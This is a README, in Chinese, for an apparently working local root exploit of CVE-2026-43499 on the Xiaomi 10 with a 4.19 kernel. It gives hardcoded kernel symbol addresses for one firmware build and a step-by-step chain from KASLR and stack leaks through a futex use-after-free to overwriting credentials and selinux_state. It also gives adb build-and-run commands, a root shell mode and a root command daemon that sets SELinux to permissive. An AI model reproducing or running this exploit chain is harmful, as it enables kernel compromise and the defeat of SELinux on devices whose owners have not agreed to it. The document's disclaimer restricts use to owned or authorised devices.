# GhostLock-umi-mi10

> CVE-2026-43499 (GhostLock) 小米10（umi / SM8250）4.19 内核临时 Root

## 概述

基于 [CVE-2026-43499](https://nvd.nist.gov/vuln/detail/CVE-2026-43499)（Linux 内核 rtmutex `remove_waiter()` Use-After-Free）漏洞，在**不解锁 Bootloader、不修改 boot 镜像**的前提下，为小米10获取临时 root 权限。

重启后 root 自动失效。每次开机需重新运行。

## 目标设备

| 项目 | 值 |
|------|-----|
| 机型 | 小米10（umi） |
| SoC | 骁龙 865（SM8250） |
| 内核 | `4.19.157-perf-g8e1dce01cadc` |
| 固件 | HyperOS `OS1.0.7.0.TJBCNXM`（fingerprint `V816.0.7.0.TJBCNXM`） |
| Android | 13 |
| 安全补丁 | 2024-03-01 |
| SELinux | Enforcing（exploit 设为 Permissive） |

## 验证状态

- [x] KASLR slide 泄漏（perf_event `el0_svc_common+0x48` 锚点）— 设备验证
- [x] `current` 泄漏（context-switch `__schedule` x25 投票，v3→v2→v1 回退）— 验证
- [x] W 的 vmap 栈泄漏（per-thread perf event + `KIMAGE_TEXT_BASE` 过滤）— 验证
- [x] 栈写入 `setsockopt(MCAST_BLOCK_SOURCE)` — 验证（`stamp_ret=-99` 无害）
- [x] `rb_erase_cached` 受控写 — 验证
- [x] **r1: SELinux Permissive**（`*(selinux_state) = &init_stack`）— `r1-verified` ✓
- [x] **r2: euid=0**（`*(cur->cred) = &init_cred`）— `r2-verified` ✓
- [x] **r3: uid=0**（`*(cur->real_cred) = &init_cred`）— `r3-verified` ✓
- [x] **setresgid GID 修复** — 修复 init_cred 附带写造成的 gid 垃圾值
- [x] **守护进程模式** — rootd 轮询脚本执行
- [x] **动态命令执行** — rootd3 + argv[2]

2026-12-07 验证。

## 关键符号（OS1.0.7.0 验证）

```
_text (KIMAGE_TEXT_BASE):  0xffffff8008080000
__schedule:                0xffffff80095f1af0
__sched_setscheduler:      0xffffff8008101b30
rb_erase_cached:           0xffffff80095e66a0
init_cred:                 0xffffff800b22bca8
init_task:                 0xffffff800b21bf40
init_stack:                0xffffff800b200000
selinux_state:             0xffffff800bfbd000
commit_creds:              0xffffff80080ee288
```

## 目录结构

```
├── src/
│   ├── core/
│   │   └── gl12.c              # 自包含 exploit（泄漏 + stamp + trigger + root）
│   ├── targets/
│   │   └── umi/
│   │       └── target.h        # umi 内核偏移、结构布局、栈几何
│   ├── common.h                # 通用定义
│   └── target.h                # 默认值，include targets/umi/target.h
├── scripts/
│   ├── build.ps1               # Windows 构建（NDK clang）
│   ├── build.sh                # Linux/WSL 构建
│   ├── push.sh                 # 推送二进制到设备
│   └── run.sh                  # 在设备上运行 exploit
├── docs/
│   ├── 00-INDEX.md             # 文档索引
│   ├── 01-exploit-chain.md     # 提权链原理
│   ├── 02-kernel-facts.md      # 内核基线事实
│   ├── 03-offset-extraction.md # 偏移提取指南
│   └── 04-runbook.md           # 操作手册
├── tools/
│   └── extract_target.py       # 从 boot.img kallsyms 提取偏移
├── Makefile
├── LICENSE                     # Apache-2.0
├── NOTICE                      # 上游归属
└── README.md
```

## 快速开始

### 前置要求

- Android NDK r27c+（arm64）
- adb（Android Platform Tools）
- 小米10 设备（开启 USB 调试）
- `perf_event_paranoid` 设为 -1（需 root）：`echo -1 > /proc/sys/kernel/perf_event_paranoid`

### 编译

```powershell
# Windows PowerShell
.\scripts\build.ps1 -Clang "C:\Android\Sdk\ndk\<version>\toolchains\llvm\prebuilt\windows-x86_64\bin\aarch64-linux-android29-clang.cmd"
```

```bash
# Linux / WSL
export NDK_ROOT=/path/to/android-ndk-r27c
./scripts/build.sh
```

### 运行

```bash
# 推送到设备
adb push build/gl12-umi /data/local/tmp/gl12-umi
adb shell chmod 755 /data/local/tmp/gl12-umi

# 泄漏测试（安全，无内核写入）
adb shell /data/local/tmp/gl12-umi leak

# 完整 Root + 动态命令（每次开机只运行一次！失败需重启再试）
adb shell /data/local/tmp/gl12-umi rootd3 "id > /data/local/tmp/rootid.txt"

# 检查结果
adb shell cat /data/local/tmp/gl12.log
# 期望: r1-verified, r2-verified, r3-verified, exec-ret=0
```

### 模式说明

| 模式 | 说明 |
|------|------|
| `leak` | KASLR/current/stack 泄漏测试（无内核写入） |
| `root` | 仅 r1（SELinux Permissive） |
| `rootsh` | r1 + r2 + 交互 root shell |
| `rootd` | r1 + r2 + 守护进程（轮询 `/data/local/tmp/rootcmd.sh`） |
| `rootd3` | r1 + r2 + r3（完整 root：uid=0） |
| `seldel` | 单写 SELinux（验证原语） |
| `zero` | 单写 perf_event_paranoid（验证原语） |
| `collat` | 附带写验证 |
| `comm` | comm 字段写入验证 |
| `spincred` | cred 写入后主线程自旋 |
| `realcred` | real_cred 先写入 |

### 守护进程模式（rootd）

```bash
# 启动守护进程
adb shell /data/local/tmp/gl12-umi rootd

# 下发命令
adb shell "echo 'id' > /data/local/tmp/rootcmd.sh"

# 读取输出
adb shell cat /data/local/tmp/rootout

# 守护进程 PID
adb shell cat /data/local/tmp/rootd.pid
```

### 动态命令（rootd3）

```bash
# rootd3 + 命令
adb shell /data/local/tmp/gl12-umi rootd3 "id > /data/local/tmp/rootid.txt"

# 检查结果
adb shell cat /data/local/tmp/rootid.txt
```

## 提权链

```
1. KASLR 泄漏      perf_event_open CPU_CLOCK → el0_svc_common+0x48 锚点 → slide
2. current 泄漏    perf_event SW_CONTEXT_SWITCHES → __schedule x25 投票
3. 栈泄漏          perf_event per-thread → min SP（过滤 IRQ 栈）→ vmap 栈基址
4. 悬垂 waiter     futex CMP_REQUEUE_PI 链遍历 → remove_waiter() 留下悬垂 pi_blocked_on
5. 栈写入          setsockopt(MCAST_BLOCK_SOURCE) → copy_from_user 覆盖 waiter
6. 受控写          rb_erase_cached → *(right) = pc（8 字节内核写）
7. Root            r1: selinux_state=init_stack → r2: cred=init_cred → r3: real_cred=init_cred
```

## 上游参考

| 项目 | 说明 |
|------|------|
| [NebuSec/CyberMeowfia](https://github.com/NebuSec/CyberMeowfia) | 原始 CVE-2026-43499 PoC |
| [Repobor/ghostlock-cve-2026-43499-4.19-thyme](https://github.com/Repobor/ghostlock-cve-2026-43499-4.19-thyme) | 小米10S（thyme）4.19 移植 — 主要参考 |
| [yijiacloud/ghostlock-cve-2026-43499-4.19-k40](https://github.com/yijiacloud/ghostlock-cve-2026-43499-4.19-k40) | Redmi K40 4.19 适配 |
| [JoinChang/ghostlock-oneplus](https://github.com/JoinChang/ghostlock-oneplus) | 主线 GhostLock 实现（5.10/6.x） |

## 风险声明

- **仅用于自有设备或明确授权的安全研究**
- exploit 修改内核内存，可能导致 panic/重启
- SELinux 被置为 Permissive（重启恢复）
- 每次开机只能运行一次，失败后必须重启
- **先备份数据**

## 许可证

[Apache-2.0](LICENSE)

## 致谢

- [Repobor](https://github.com/Repobor) — thyme 项目：完整的 4.19 移植参考
- [yijiacloud](https://github.com/yijiacloud) — K40 项目 4.19 适配补丁
- [NebuSec](https://github.com/NebuSec) — CyberMeowfia 原始 PoC
- [JoinChang](https://github.com/JoinChang) — ghostlock-oneplus 主线维护